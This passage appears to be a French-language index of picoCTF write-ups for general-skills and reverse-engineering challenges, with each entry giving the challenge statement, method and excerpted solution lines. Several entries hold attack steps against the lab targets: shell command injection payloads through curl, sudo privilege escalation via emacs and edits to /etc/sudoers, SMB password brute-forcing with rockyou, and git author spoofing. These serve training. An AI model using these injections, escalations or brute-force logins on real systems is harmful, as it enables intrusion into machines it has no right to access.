- Énoncé : > Can you crack the password to get the flag? > Download the password checker [here](https://challenge-files.cylabacademy.net/library/227623e9501e3a811cdf5b1c7a2079f75b2e9ab243364a38830e0a4a2943ce2e/level2.py) and you'll > need the encrypted [flag](https://challenge-files.cylabacademy.net/library/22

## PW Crack 3 — general-skills #247
- Méthode : crack MD5 + XOR
  - `> [hash](https://challenge-files.cylabacademy.net/library/2b741086a592ccabd501acc798dfc974c0193e71c166b3addef3f87a6e572943/level3.hash.bin) in the same directory too.`
  - `Méthode : **crack MD5 + XOR**.`
  - `Le script compare `md5(password)` à `level3.hash.bin`. En testant les candidats on trouve `a9de`, puis on déchiffre le `.enc` par XOR avec ce mot de passe (clé répétée).`

## PW Crack 4 — general-skills #248
- Méthode : crack MD5 + XOR
  - `> [hash](https://challenge-files.cylabacademy.net/library/b1fecac0629eeb07add3a4371c6449060a0abbbbd461b98cd2b383f66d32fbb0/level4.hash.bin) in the same directory too.`
  - `Méthode : **crack MD5 + XOR**.`
  - `Le script compare `md5(password)` à `level4.hash.bin`. En testant les candidats on trouve `ea43`, puis on déchiffre le `.enc` par XOR avec ce mot de passe (clé répétée).`

## PW Crack 5 — general-skills #249
- Méthode : crack MD5 + XOR
  - `> [hash](https://challenge-files.cylabacademy.net/library/ab8c1cf7e7d8fda84ad80d01a77290b4ea24c6998837de149a179b1216941290/level5.hash.bin) in the same directory too. Here's a`
  - `Méthode : **crack MD5 + XOR**.`
  - `Le script compare `md5(password)` à `level5.hash.bin`. En testant les candidats on trouve `7e5f`, puis on déchiffre le `.enc` par XOR avec ce mot de passe (clé répétée).`

## runme.py — general-skills #250
- Méthode : exécution du script
- Énoncé : > Run the `runme.py` script to get the flag. Download the script with your > browser or with `wget` in the webshell. > [Download runme.py Python script](https://challenge-files.cylabacademy.net/library/e4f0c4525ade26a755d6b5c3ce5b220a10c295879c2c3b75385e3a6c9e1ae697/runme.py)
  - `> browser or with `wget` in the webshell.`
  - `> [Download runme.py Python script](https://challenge-files.cylabacademy.net/library/e4f0c4525ade26a755d6b5c3ce5b220a10c295879c2c3b75385e3a6c9e1ae697/runme.py)`
  - `Le script affiche le flag à l'exécution : `python3 runme.py`.`

## Serpentine — general-skills #251
- Méthode : str_xor avec clé enkidu
- Énoncé : > Find the flag in the Python script! > [Download Python script](https://challenge-files.cylabacademy.net/library/5cb6e7ec1292ddc3129e08a71c9e79b3cf1aac310ad9656a27b904aac92651cf/serpentine.py)
  - `> Find the flag in the Python script!`
  - `> [Download Python script](https://challenge-files.cylabacademy.net/library/5cb6e7ec1292ddc3129e08a71c9e79b3cf1aac310ad9656a27b904aac92651cf/serpentine.py)`

## First Find — general-skills #320
- Méthode : unzip + grep
- Énoncé : > Unzip this archive and find the file named 'uber-secret.txt' > - [Download zip file](https://challenge-files.cylabacademy.net/library/72ca8cb60e55a597886dfb8e20bdb28d3ea7e73ca72987eb813a3558a8dd22bf/files.zip)

## Big Zip — general-skills #322
- Méthode : grep recursif dans une archive
- Énoncé : > Unzip this archive and find the flag. > - [Download zip file](https://challenge-files.cylabacademy.net/library/b150f6f4d21f46fc2bba57ef49c7305541fa8e9bfa4241dfe8d066b99de56200/big-zip-files.zip)

## what's a net cat? — general-skills #34
- Énoncé : > Using netcat (nc) is going to be pretty important. Can you connect to `chatelaine.cylabacademy.net` at port `20325` to get the flag?
  - `> Using netcat (nc) is going to be pretty important. Can you connect to `chatelaine.cylabacademy.net` at port `20325` to get the flag?`
  - ``nc chatelaine.cylabacademy.net 20325` → le service renvoie directement le flag.`
  - ``nc` est l'outil de base : `nc host port` puis lecture. Toujours fermer stdin (`< /dev/null`) en script.`

## chrono — general-skills #347
- Méthode : cron
- Énoncé : > How to automate tasks to run at intervals on linux servers?
  - `SSH sur la machine, puis `cat /etc/crontab` : le flag est en commentaire dans le fichier de taches planifiees.`

## 35 — Based — general-skills #35
- Énoncé : Un service réseau demande de convertir des données entre plusieurs bases (binaire, octal, hexadécimal) pour reconstituer des mots. La validation se fait en trois questions, avec un temps limité (environ 45 secondes), d'où la nécessité d'automatiser.
  - `nc <HOST> 29221`
  - `from pwn import *`

## Permissions — general-skills #363
- Méthode : sudo vi -> shell root
- Énoncé : > Can you read files in the root file?
  - `Méthode : **sudo vi -> shell root**.`

## strings it — general-skills #37
- Énoncé : > Can you find the flag in [file](https://challenge-files.cylabacademy.net/library/badce1db694f2fe71ecd915ef2eeb78d799c90b1bc230960ce03ef0074573616/strings) without running it?
  - `> Can you find the flag in [file](https://challenge-files.cylabacademy.net/library/badce1db694f2fe71ecd915ef2eeb78d799c90b1bc230960ce03ef0074573616/strings) without running it?`
  - ``strings -n 6` sur le binaire puis grep du motif de flag.`
  - ``strings` révèle le texte lisible sans exécuter le binaire.`

## repetitions — general-skills #371
- Méthode : base64 iteratif
- Énoncé : > Can you make sense of this file? > Download the file [here](https://challenge-files.cylabacademy.net/library/3e04c9f11ecb43e2f1699c5ff08e1b555cf005f0e2114ad47a4607bfb5c8016f/enc_flag).
  - `Méthode : **base64 iteratif**.`
  - `Le fichier contient du base64 encode plusieurs fois de suite : decoder en boucle jusqu'a obtenir le flag.`

## Special — general-skills #377
- Méthode : bypass du spell-checker par variables
  - `Méthode : **bypass du spell-checker par variables**.`

## Specialer — general-skills #378
- Méthode : shell sans commandes : globbing + $(<file)

## useless — general-skills #384
- Méthode : man page
- Énoncé : > There's an interesting script in the user's home directory
  - `SSH sur la machine, `ls` montre un script `useless` (calculatrice). Le flag est dans sa **page de manuel** : `man useless`.`

## 390 — ASCII Numbers — general-skills #390
- Énoncé : « Convertissez la chaîne de nombres ASCII suivante en une chaîne lisible : »
  - `echo "70 69 63 6f 43 54 46 7b ... 7d" | xxd -r -p`
  - ``xxd -r -p` attend des octets hexadécimaux sans préfixe : il faut retirer les `0x` au préalable, par exemple avec `sed` :`
  - `sed 's/0x//g' <<< "0x70 0x69 0x63 0x6f ..." | tr -d ' \n' | xxd -r -p`
  - `- **`xxd -r -p` avec les préfixes** : l'outil s'arrête sur le premier `x` et rend une sortie tronquée.`
  - `- **Confondre ASCII et UTF-8** : ici tout tient sur un octet par caractère ; sur un texte accentué, `chr` produirait autre chose que `xxd`.`

## binhexa — general-skills #404
- Méthode : opérations binaires interactives
- Énoncé : > How well can you perfom basic binary operations?

## Blame Game — general-skills #405
- Méthode : git log -p (historique complet)
- Énoncé : > Someone's commits seems to be preventing the program from working. Who is it? > > You can download the challenge files here: > > - [challenge.zip](https://challenge-files.cylabacademy.net/library/5b75c6f8e836ba15c383c89de1c30922154130705b717ae60658810cc0bd5ffe/challenge.zip)
  - `Méthode : **git log -p (historique complet)**.`

## Collaborative Development — general-skills #410
- Méthode : branches git
- Énoncé : > My team has been working very hard on new features for our flag printing program! I wonder how they'll work together? > > You can download the challenge files here: > > - [challenge.zip](https://challenge-files.cylabacademy.net/library/39ef02ffbc2e61ad2188b7eef96c2cbf21f71c9512f32ed708e06d6a9c56fd
  - `Méthode : **branches git**.`

## Commitment Issues — general-skills #411
- Méthode : git log -p (fichier supprime)
- Énoncé : > I accidentally wrote the flag down. Good thing I deleted it! > > You download the challenge files here: > > - [challenge.zip](https://challenge-files.cylabacademy.net/library/cbe1762032f789800c389f1c9a26f7a5f1cbe8dfb738ee1fede29023a3981b18/challenge.zip)
  - `Méthode : **git log -p (fichier supprime)**.`

## endianness — general-skills #414
- Méthode : conversion little/big endian
- Énoncé : > Know of little and big endian? > > [Source](https://challenge-files.cylabacademy.net/library/d0e5a23c583ee9bba2ad6da69bfd03b5b5204fd956cac139a9a587116e653240/flag.c)

## Super SSH — general-skills #424
- Méthode : connexion ssh
- Énoncé : > Using a Secure Shell (SSH) is going to be pretty important.
  - `> Using a Secure Shell (SSH) is going to be pretty important.`
  - `Méthode : **connexion ssh**.`
  - `Connexion SSH avec les identifiants fournis, puis `cat flag.txt`.`

## Time Machine — general-skills #425
- Méthode : git log
- Énoncé : > What was I last working on? I remember writing a note to help me remember... > > You can download the challenge files here: > > - [challenge.zip](https://challenge-files.cylabacademy.net/library/7272719b133b310bdbdcf12a116dd4499cd5d2c7247ee62e50f0a113aebfcdfb/challenge.zip)
  - `Méthode : **git log**.`

## SansAlpha — general-skills #436
- Méthode : shell sans lettres : globbing + expansion
- Énoncé : > The Multiverse is within your grasp! Unfortunately, the server that contains > the secrets of the multiverse is in a universe where keyboards only have > numbers and (most) symbols.

## dont-you-love-banners — general-skills #437
- Méthode : symlink sur le banner root
- Énoncé : > Can you abuse the banner?

## Binary Search — general-skills #442
- Méthode : SSH interactif : bissection
  - `Méthode : **SSH interactif : bissection**.`

## Rust fixme 1 — general-skills #461
- Méthode : correction Rust + compilation
- Énoncé : > Have you heard of Rust? Fix the syntax errors in this Rust file to print the flag! > > Download the Rust code [here](https://challenge-files.cylabacademy.net/library/b9cfc84c442958b8ac848ddc0692bed9ef01a15877b8d37f36afbe68b5849acc/fixme1.tar.gz).

## Rust fixme 2 — general-skills #462
- Méthode : correction Rust + compilation
- Énoncé : > The Rust saga continues? I ask you, can I borrow that, pleeeeeaaaasseeeee? > > Download the Rust code [here](https://challenge-files.cylabacademy.net/library/048c73621a97b98cde18eae5a9495279f2396cb64c65235bb310e7ad26d726ac/fixme2.tar.gz).

## Rust fixme 3 — general-skills #463
- Méthode : correction Rust + compilation
- Énoncé : > Have you heard of Rust? Fix the syntax errors in this Rust file to print the flag! > > Download the Rust code [here](https://challenge-files.cylabacademy.net/library/6df8b7779faf29e53f515922041d99bc26381a332ca090c291ba20577ac7cf92/fixme3.tar.gz).

## FANTASY CTF — general-skills #471
- Méthode : fiction interactive automatisee
- Énoncé : > Play this short game to get familiar with terminal applications and some of the > most important rules in scope for picoCTF.

## 48 — plumbing — general-skills #48
- Énoncé : Un service réseau renvoie un flux continu de lignes sans intérêt (« Not a flag either », « I don't think this is a flag either », etc.) parmi lesquelles se trouve une seule ligne au format du flag. L'indice parle de « pipe » et de la nécessité de garder la sortie du programme hors d'un fichier.
  - `nc <HOST> 7480`
  - `- **Rediriger la sortie vers un fichier** (`nc host port > out.txt`) puis chercher dedans. Cela`
  - `oblige à attendre la fermeture de la connexion, puisque `nc` écrit au fil de l'eau mais que le`
  - `- **Brancher directement `stdout` de `nc` sur `stdin` de `grep`** avec le tube `|`. `grep` ne laisse`
  - `nc <HOST> 7480 | grep picoCTF`
  - `nc <HOST> 7480 | grep -m1 picoCTF`
  - `nc <HOST> 7480 | grep -a --line-buffered picoCTF`
  - `nc <HOST> 7480 > out.txt && grep picoCTF out.txt`
  - ``-m1` arrête `grep` après la première correspondance, ce qui ferme le tube et fait terminer `nc` :`
  - `nc <HOST> 7480 | pv > /dev/null`

## YaraRules0x100 — general-skills #483
- Méthode : regle YARA soumise à un checker de 64 testcases (faux négatifs + faux positifs)
- Énoncé : > socat - TCP:xebec.cylabacademy.net:<port>
  - `> socat - TCP:xebec.cylabacademy.net:<port>`

## 49 — flag_shop — general-skills #49
- Énoncé : Un service de vente de flags propose deux articles : des contrefaçons à 900 unités et le « 1337 Flag » à 100 000 unités, alors que le compte de départ contient 1 100 unités. Le code source C est fourni et l'indice évoque le complément à deux (« Two's complement can do some weird things when numbers 
  - `nc <HOST> 4906`
  - `from pwn import *`

## Log Hunt — general-skills #527
- Méthode : fragments de log
- Énoncé : > Our server seems to be leaking pieces of a secret flag in its logs. The parts are scattered and sometimes repeated. Can you reconstruct the original flag? > Download the [logs](https://challenge-files.cylabacademy.net/library/fefc39d7d9da79e3c3f78f0d7f12f520ca703a48a89fa1cac6856a5c2127a4e9/server.

## Warmed Up — general-skills #58
- Énoncé : > What is 0x3D (base 16) in decimal (base 10)?

## Bases — general-skills #67
- Énoncé : > What does this `bDNhcm5fdGgzX3IwcDM1` mean? I think it has something to do with bases.
  - `Chaîne en base64 (alphabet `A-Za-z0-9+/`, longueur multiple de 4 attendue). `base64.b64decode('bDNhcm5fdGgzX3IwcDM1')` → `l3arn_th3_r0p35`.`
  - `« bases » dans l'énoncé = base64/base32/hex. Reconnaître l'alphabet avant de décoder.`

## 710 — MultiCode — general-skills #710
- Énoncé : « We intercepted a suspiciously encoded message, but it's clearly hiding a flag. No encryption, just multiple layers of obfuscation. Can you peel back the layers and reveal the truth? »
  - `Trois indices convergent vers du **base64** :`
  - `1. **Base64** → on obtient une longue suite de chiffres et de lettres `a`–`f`. C'est de`
  - `From Base64 → From Hex (delimiter: None) → URL Decode → ROT13`
  - `entrée, la chaîne est interprétée de travers. Il faut explicitement `None` puisque la sortie base64`
  - `python3 - <<'EOF'`
  - `import base64, binascii, urllib.parse, codecs`
  - `s = base64.b64decode(s).decode()`
  - `import re, base64, urllib.parse, codecs`
  - `produit des octets aléatoires. Même remarque pour base64, qui est un sur-ensemble très large : il`
  - `Aucune de ces transformations n'ajoute d'entropie : base64, hexadécimal et percent-encoding sont des`

## 712 — Password Profiler — general-skills #712
- Énoncé : Le fichier intercepté ne contient que le **SHA-1** d'un mot de passe — inexploitable directement, puisqu'un hash est à sens unique. Le challenge livre aussi des informations personnelles sur la cible. Trois fichiers : `userinfo.txt`, `hash.txt` et `check_password.py`. Il faut générer une wordlist su
  - `puisqu'un hash est à sens unique. Le challenge livre aussi des informations personnelles sur la`
  - `cible. Trois fichiers : `userinfo.txt`, `hash.txt` et `check_password.py`. Il faut générer une`
  - `cat hash.txt`
  - ``sha1(p.encode()).hexdigest()` et on compare à `hash.txt`. Le coût est linéaire en nombre de`
  - `python3 cupp.py -i`
  - `python3 check_password.py`
  - `python3 -c "import hashlib; print(hashlib.sha1(b'Aj_15901990').hexdigest())"`
  - `échouer les tables précalculées. Ici la faiblesse est double : hash nu **et** espace de recherche`
  - `- **Pas de sel** : le hash est nu ; inutile de lancer `hashcat` sur rockyou, le profil est fourni.`

## 724 — bytemancy 2 — general-skills #724
- Énoncé : « Can you conjure the right bytes? »
  - `data = sys.stdin.buffer.readline().rstrip(b"\n")`
  - `- la lecture se fait avec `sys.stdin.buffer`, donc en **mode binaire brut**. Aucun décodage de texte`
  - `la représentation d'une donnée et la donnée elle-même — et Python encourage la confusion, parce que`
  - `1. `python3 -c "print(b'\xff'*3)"` n'envoie pas trois octets `0xFF`. `print` appelle `str()` sur`
  - `2. Sans le préfixe `b`, `print('\xff')` envoie le caractère `U+00FF`, que Python encode en **UTF-8**`
  - `python3 - <<'PY'`
  - `from pwn import remote, context`
  - ``send` rend le payload explicite.`
  - `python3 -c "import sys; sys.stdout.buffer.write(b'\xff\xff\xff\n')" | nc <HOST> <PORT>`
  - ``sys.stdout.buffer` contourne l'encodage de `sys.stdout` : les octets sont écrits tels quels sur le`

## 730 — bytemancy 3 — general-skills #730
- Énoncé : « Can you conjure the right bytes? »
  - `strippé, il aurait fallu identifier les quatre fonctions par leur code dans Ghidra ou radare2. Ici,`
  - ``objdump -d spellbook | grep '<ember_sigil>'` : la table des symboles peut mentir si le binaire a été`
  - `from pwn import *`
  - `Toute la difficulté est là : le payload n'est pas une chaîne, c'est une structure binaire.`

## 732 — KSECRETS — general-skills #732
- Énoncé : « We have a kubernetes cluster setup and the flag is in the secrets. You think you can get it? »
  - `défaut, ces objets ne sont **pas chiffrés au repos** : ils sont seulement **encodés en base64**.`
  - `C'est un point souvent mal compris : base64 n'est pas du chiffrement, c'est un encodage de transport.`
  - `-o jsonpath='{.data.flag}' | base64 -d ; echo`
  - `La valeur renvoyée par `jsonpath` est la chaîne base64 **du champ `data`** : elle est directement`
  - `etcd, encodé en base64 pour rester du JSON valide. Sans configuration explicite de chiffrement au`
  - `- **Décoder deux fois** : `-o yaml` affiche déjà la valeur base64 du champ `data`. Un `base64 -d` sur`
  - `en base64. Confondre les deux fait décoder du texte déjà lisible.`

## 734 — Printer Shares 2 — general-skills #734
- Énoncé : « A Secure Printer is now in use. I'm confident no one can leak the message again... or can you? »
  - `Suite de *Printer Shares* : le service expose du partage de fichiers SMB, et il faut retrouver le`
  - `- **`hydra`** ne sait faire du SMB qu'en **SMBv1** pour ce module ; le service ne l'accepte pas (ou`
  - `- **NetExec** (`nxc`), qui gère SMB2/3 et le décodage des mots de passe correctement :`
  - ``nxc smb <HOST> --port <PORT> -u 'joe' -p rockyou.txt` ;`
  - `nxc smb <HOST> --port <PORT> -u 'joe' -p /usr/share/wordlists/rockyou.txt --ignore-pw-decoding`
  - `- `--ignore-pw-decoding` évite que NetExec interprète les entrées de la wordlist comme des chaînes`
  - `SMB distingue deux couches : l'**authentification** (identité) et l'**autorisation** (droit de lire`
  - `problème de version SMB, pas un mauvais mot de passe. Basculer sur NetExec ou `smbclient`.`

## 735 — SUDO MAKE ME A SANDWICH — general-skills #735
- Énoncé : « Can you read the flag? I think you can! »
  - `Accès SSH à la machine du challenge, avec un `flag.txt` dans le répertoire de l'utilisateur. Le titre`
  - `est un indice appuyé : il y a une règle `sudo` exploitable, et le sandwich est une métaphore de`
  - `ssh ctf-player@<HOST> -p <PORT>`
  - `pas lisible par `ctf-player`. Sans le sudo, le challenge s'arrête là.`
  - ``sudo -l` est **la** commande du challenge :`
  - `un fichier ou de lancer une commande devient une porte dérobée dès qu'il est autorisé via `sudo`.`
  - `1. **la plus directe** — `sudo /bin/emacs flag.txt` ouvre simplement le fichier en root et l'affiche.`
  - `sudo /bin/emacs flag.txt`
  - `Le fichier s'ouvre dans emacs, avec les droits de root. Le contenu du buffer est le flag. On quitte`
  - `sudo /bin/emacs -Q -nw`

## 740 — Piece by Piece — general-skills #740
- Énoncé : « After logging in, you will find multiple file parts in your home directory. These parts need to be combined and extracted to reveal the flag. »
  - `Un accès SSH à la machine du challenge est fourni : tout se joue dans le répertoire personnel de l'utilisateur `ctf-player`.`
  - `ssh ctf-player@<HOST> -p <PORT>`

## 741 — Printer Shares 3 — general-skills #741
- Énoncé : « I accidentally left the debug script in place... Well, I think that's fine - No one could possibly access my super secure directory. »
  - `Troisième volet de la série *Printer Shares*. Le serveur SMB de l'instance héberge cette fois un partage public et un répertoire qualifié de « super secure ».`

## 742 — bytemancy 0 — general-skills #742
- Énoncé : > Can you conjure the right bytes? Download `app.py` and recover the exact input the server expects.
  - `python3 -c 'print(chr(101))' # e`
  - `python3 -c 'print(hex(ord("e")))' # 0x65`
  - `python3 -c 'print("\x65\x65\x65")' # eee`
  - `echo 'eee' | nc <HOST> <PORT>`
  - `printf 'eee' | nc -q 1 <HOST> <PORT>`
  - `- **Le `\r` sous Windows.** Un `printf` depuis un terminal mal configuré peut produire `eee\r\n` ; le `\r` reste et casse l'égalité. Vérifier avec `printf 'eee' | xxd`.`
  - `- **Fermer la connexion trop tôt.** `nc` sans `-q` peut couper avant la réponse ; `-q 1` laisse une seconde au serveur pour répondre.`

## 748 — ABSOLUTE NANO — general-skills #748
- Énoncé : > You have complete power with nano. Think you can get the flag?
  - `Un accès SSH à la machine du challenge est fourni. L'utilisateur doit élever ses privilèges pour lire `/flag`.`
  - `Premier réflexe sur une machine Linux dont on veut lire un fichier racine : énumérer les droits sudo.`
  - `C'est le cas d'école des éditeurs autorisés par `sudo` : l'outil est légitime, son usage ne l'est pas.`
  - `sudo nano /etc/sudoers`
  - `%sudo ALL=(ALL:ALL) ALL`
  - `sudo -l # la nouvelle règle apparaît`
  - `sudo -i # ou simplement :`
  - `sudo cat /flag`
  - `La règle prend effet immédiatement, sans redémarrage ni reconnexion : `sudo` relit le fichier à chaque invocation.`

## 756 — Failure Failure — general-skills #756
- Énoncé : > Welcome to Failure Failure - a high-availability system challenge. It simulates a real-world > failover scenario where one server is prioritized over the other. A load balancer stands between > you and the flag - it won't hand over the flag until you force its hand.
  - `curl -s -o /dev/null -w '%{http_code}\n' http://<HOST>:<PORT>/ # 200 sur le primaire`
  - `Le premier `curl` donne `200` et la réponse « No flag in this service » : on est bien sur le primaire.`
  - `seq 1 500 | xargs -P50 -I {} curl -s http://<HOST>:<PORT>/ -o /dev/null`
  - `curl -s http://<HOST>:<PORT>/ # sert désormais le backup`
  - `Si le `xargs` ne sature pas assez vite, une version Python rend le débit et le compte mesurables :`
  - `backend ; le `curl` final doit être une requête indépendante.`

## 757 — ping-cmd — general-skills #757
- Énoncé : > Can you make the server reveal its secrets? It seems to be able to ping Google DNS, but what > happens if you get a little creative with your input?
  - `curl -s -d 'ip=<IP>' http://<HOST>:<PORT>/ | head -40`
  - `L'injection est « in-band » : la sortie de la commande injectée est renvoyée dans la page, à la suite`
  - `curl -s --data-urlencode 'ip=<IP> ; id' http://<HOST>:<PORT>/ | tail -20`
  - `curl -s --data-urlencode 'ip=<IP> ; ls -la' http://<HOST>:<PORT>/ | tail -30`
  - `curl -s --data-urlencode 'ip=<IP> ; cat script.txt' http://<HOST>:<PORT>/ | tail -30`
  - `curl -s --data-urlencode 'ip=<IP> ; cat flag.txt' http://<HOST>:<PORT>/ | tail -10`
  - `Le même payload fonctionne dans le formulaire, à condition d'encoder l'espace et le point-virgule :`
  - ``<IP>%20%3B%20cat%20flag.txt`. Avec `curl`, `--data-urlencode` s'en charge et évite les erreurs`
  - `- **Ne pas encoder le payload.** Un espace non encodé coupe la valeur du paramètre et seule une partie`

## 759 — Printer Shares — general-skills #759
- Énoncé : > Oops! Someone accidentally sent an important file to a network printer - can you retrieve it from > the print server?
  - `« Network printer » et « print server » désignent du partage de fichiers Windows, donc SMB. Le port`
  - `fourni confirme : ce n'est pas une interface d'impression web mais un service de fichiers SMB.`
  - `dernier est un canal interne SMB, pas un répertoire : la cible est `shares`, là où le fichier imprimé`
  - `sudo apt install -y smbclient`
  - `smb: \> recurse ON`
  - `smb: \> ls`
  - `smb: \> get flag.txt`
  - `smb: \> exit`
  - `SMB permet à un client de s'authentifier avec un contexte vide : c'est le « null session » hérité des`
  - `- **Oublier `-p <PORT>`.** Le service n'écoute pas sur le port SMB standard : la connexion reste en`

## 762 — bytemancy 1 — general-skills #762
- Énoncé : > Can you conjure the right bytes? Download `app.py` and recover the exact input the server expects.
  - `le comptage mais sur la génération du payload : il faut produire la chaîne exacte et l'envoyer sur la`
  - `python3 -c 'print(len("e" * 1751))' # 1751`
  - `Le shell ne multiplie pas les chaînes : c'est Python qui calcule, puis le tube envoie le résultat.`
  - `python3 -c "print('e' * 1751)" | nc <HOST> <PORT>`
  - `Le `recv(512)` initial n'est pas décoratif : sans lui, on peut envoyer le payload avant que le`
  - `python3 -c "import sys; p=b'e'*1751; assert len(p)==1751; sys.stdout.buffer.write(p+b'\n')" \`
  - `aucune transformation, le payload est déterminé par le seul code fourni : la difficulté est`
  - `- **Oublier le saut de ligne.** Si le serveur lit une ligne complète, un payload sans `\n` reste en`
  - `- **Envoyer le payload avant de lire la bannière.** La réponse lue est alors la bannière, ce qui`
  - `chaînes.** Passer par Python évite toute ambiguïté de quoting.`

## 764 — MY GIT — general-skills #764
- Énoncé : > I have built my own Git server with my own rules! You want the flag - make sure to push the flag. > Only `flag.txt` pushed by root (name: root, email: root@picoctf) will be updated with the flag.
  - `> I have built my own Git server with my own rules! You want the flag - make sure to push the flag.`
  - `L'instance expose un dépôt Git en HTTP et un mot de passe sur la page du challenge. Un hook côté`
  - `On commence par regarder ce que le serveur contrôle vraiment. Un objet commit Git est du texte`
  - `Les lignes `author` et `committer` sont écrites au moment du `git commit`, à partir de`
  - `commit comme légitime. C'est l'équivalent Git d'un serveur web qui ferait confiance à un en-tête`
  - `git clone http://<HOST>:<PORT>/repo.git`
  - `git config user.name root`
  - `git config user.email root@picoctf`
  - `git config --get user.name # root`
  - `git config --get user.email # root@picoctf`

## 766 — Undo — general-skills #766
- Énoncé : > Can you reverse a series of Linux text transformations to recover the original flag? Start by > searching for the flag here.
  - `nc <HOST> <PORT>`
  - `Chaque étape se présente sous la forme d'un texte déformé suivi d'une phrase du type « Base64`
  - `l'eau avec `nc` :`
  - `printf '%s\n' 'base64 -d' 'rev' "tr '-' '_'" "tr '()' '{}'" \`
  - `nc <HOST> <PORT> < /tmp/undo.txt`
  - `- **`echo` dans la commande.** Le service attend la commande seule : un `echo <texte> | base64 -d``
  - `- **`base64 -d` et les sauts de ligne.** L'outil les ignore, ce qui est souhaitable ici ; en`

## 1_wanna_b3_a_r0ck5tar — general-skills #82
- Méthode : programme Rockstar -> ASCII
- Énoncé : > I wrote you another [song](https://challenge-files.cylabacademy.net/library/1961679e482fd1537dc967de3770d328b08c5821425e25289559a3d5029fc4ef/r0ck5tar-lyrics.txt). Put the flag in the <REDACTED> flag format

## First Grep — general-skills #85
- Énoncé : > Can you find the flag in the file?
  - `- Le ROT13 et le base64 sont des **encodages**, pas du chiffrement : ils se décodent en une ligne.`

## 2warm — general-skills #86
- Énoncé : > Can you convert the number 42 (base 10) to binary (base 2)?

## Nothing Up My Sleeve — general-skills #91
- Méthode : telechargement direct
- Énoncé : > Let's check that your internet connection is working. This flag is 'in-the-clear', I promise! > > Download [flag.txt](https://challenge-files.cylabacademy.net/library/7a2d73afcf61879089df15c526cb7c833947dd7fa6aeb074eeacf4eb6a5ce096/flag.txt)

## vault-door-8 — reverse-engineering #10
- Méthode : inversion des swaps de bits
- Technique : inversion des swaps de bits.

## Let's get dynamic — reverse-engineering #102
- Méthode : reconstruction du flag à l'exécution
- Énoncé : > Can you tell what this file is reading? > [chall.S](https://challenge-files.cylabacademy.net/library/171de0fab6f277eec75d4451f49dfe9ef7ce7fba671058c58bb0d455a3a4086c/chall.S)

## Transformation — reverse-engineering #104
- Méthode : decodage 16 bits
- Énoncé : > I wonder what this really is... > [enc](https://challenge-files.cylabacademy.net/library/a66c4924e86aac8724fa7824ba587586d87c47254dc421afc3abeef71a039120/enc) > > ``` > ''.join([chr((ord(flag[i]) << 8) + ord(flag[i + 1])) for i in range(0, len(flag), 2)]) > ```

## ARMssembly 3 — reverse-engineering #106
- Méthode : lecture d'assemblee ARM
- Énoncé : > What integer does this program print? > > Flag format: <REDACTED> -> (hex, lowercase, no 0x, and 32 bits. ex. 5614267 would be <REDACTED>) > Use argument a: 605030239 > > File: [chall_3.S](https://challenge-files.cylabacademy.net/library/e1832c0e785b1f513d13f58ee9c730102098a95b1c2b94e818cb078c96f5

## droids0 — reverse-engineering #11
- Méthode : XOR repetitif dans la lib native
- Énoncé : > Where do droid logs go. Check out this [file](https://challenge-files.cylabacademy.net/library/c763076c81f2aa0246d033d213f4223cbb6ac3cc333b980eb134517010e4024c/zero.apk).
  - `Méthode : **XOR repetitif dans la lib native**.`

## ARMssembly 1 — reverse-engineering #111
- Méthode : résolution algebrique de l'assembleur ARM
- Énoncé : > For what argument does this program print "win"? > > Flag format: <REDACTED> -> (hex, lowercase, no 0x, and 32 bits. ex. 5614267 would be <REDACTED>) > Variables: a = 60, b = 0, c = 3 > > File: [chall_1.S](https://challenge-files.cylabacademy.net/library/faf1dc0995a3edfb49290cb451b6c151521d8979a6b

## Powershelly — reverse-engineering #119
- Méthode : inversion d'une permutation + chaîne XOR PowerShell
- Énoncé : > It's not a bad idea to learn to read Powershell. We give you the output, but do you think you can find the input? > [rev_PS.ps1](https://challenge-files.cylabacademy.net/library/938553779e78784855f3bf62b3fa104d589bdf501a910a5cd668ffcccffd1fc8/rev_PS.ps1) [output.txt](https://challenge-files.cylaba
  - `Méthode : **inversion d'une permutation + chaîne XOR PowerShell**.`

## vault-door-1 — reverse-engineering #12
- Méthode : reconstruction par charAt
- Technique : reconstruction par charAt.
- Énoncé : > This vault uses some complicated arrays! I hope you can make sense of it, special agent. The source code for this vault is here: [VaultDoor1.java](https://challenge-files.cylabacademy.net/library/9009823ee26b4bc37609526fc19c7ab48e8967196dc49b7e7745416752b61b9b/VaultDoor1.java)

## keygenme-py — reverse-engineering #121
- Méthode : sha256 tronque
- Énoncé : > [keygenme-trial.py](https://challenge-files.cylabacademy.net/library/f4454c2722efb6225e1ebabff8e0d802c592aef27e436433863773badc76a1f7/keygenme-trial.py)

## Easy as GDB — reverse-engineering #122
- Méthode : static reversing
- Énoncé : > The flag has got to be checked somewhere...
  - `au desassemblage, pas besoin de gdb.`
  - `2. `transform` est une involution : il n'applique que des XOR, avec la même suite de clés`
  - `flag = transform(D, len) # 1714 tours de XOR`

## Shop — reverse-engineering #134
- Méthode : quantite negative
- Énoncé : > Best Stuff - Cheap Stuff, Buy Buy Buy...

## droids1 — reverse-engineering #14
- Méthode : XOR répétitif clé=mot de passe dans la lib native
- Énoncé : > Find the pass, get the flag. Check out this [file](https://challenge-files.cylabacademy.net/library/9660a88d9399f1bdcd2a86ab0cef32c7be0e82a0bbf002f68623ef7c7495f062/one.apk).
  - `Méthode : **XOR répétitif clé=mot de passe dans la lib native**.`

## Checkpass — reverse-engineering #149
- Méthode : spn inversion
- Énoncé : > What is the password? Flag format: <REDACTED>
  - `Le contrôle final compare `R3(R2(R1(R0(x))))[i]` à `TABLE[i]`. On inverse en une passe, de la`
  - `Le binaire répond `Success`. 30 lignes de Python contre une session de debugger.`
  - `- Une permutation + substitution se defait analytiquement. Avant de sortir gdb, lire la`

## ARMssembly 2 — reverse-engineering #150
- Méthode : lecture d'assemblee ARM
- Énoncé : > What integer does this program print? > > Flag format: <REDACTED> -> (hex, lowercase, no 0x, and 32 bits. ex. 5614267 would be <REDACTED>) > Use argument a: 2729572966 > > File: [chall_2.S](https://challenge-files.cylabacademy.net/library/fbfcc54038a39e5157f9622cc566610d735af7f60b52cfbe447be69653b

## Rolling My Own — reverse-engineering #151
- Méthode : md5 shellcode reversing
- Énoncé : > A password checker that stores no password: the password is hashed and the hash bytes are executed as machine code.
  - `> A password checker that stores no password: the password is hashed and the hash bytes are executed as machine code.`
  - `2. construit un buffer, le decoupe en **chunks de 12 octets**, MD5 chacun ;`
  - `4. concatene ces 4 tranches -> **16 octets** dans un buffer `mmap` + `mprotect` RWX ;`
  - `5. appelle ce buffer comme du code ;`
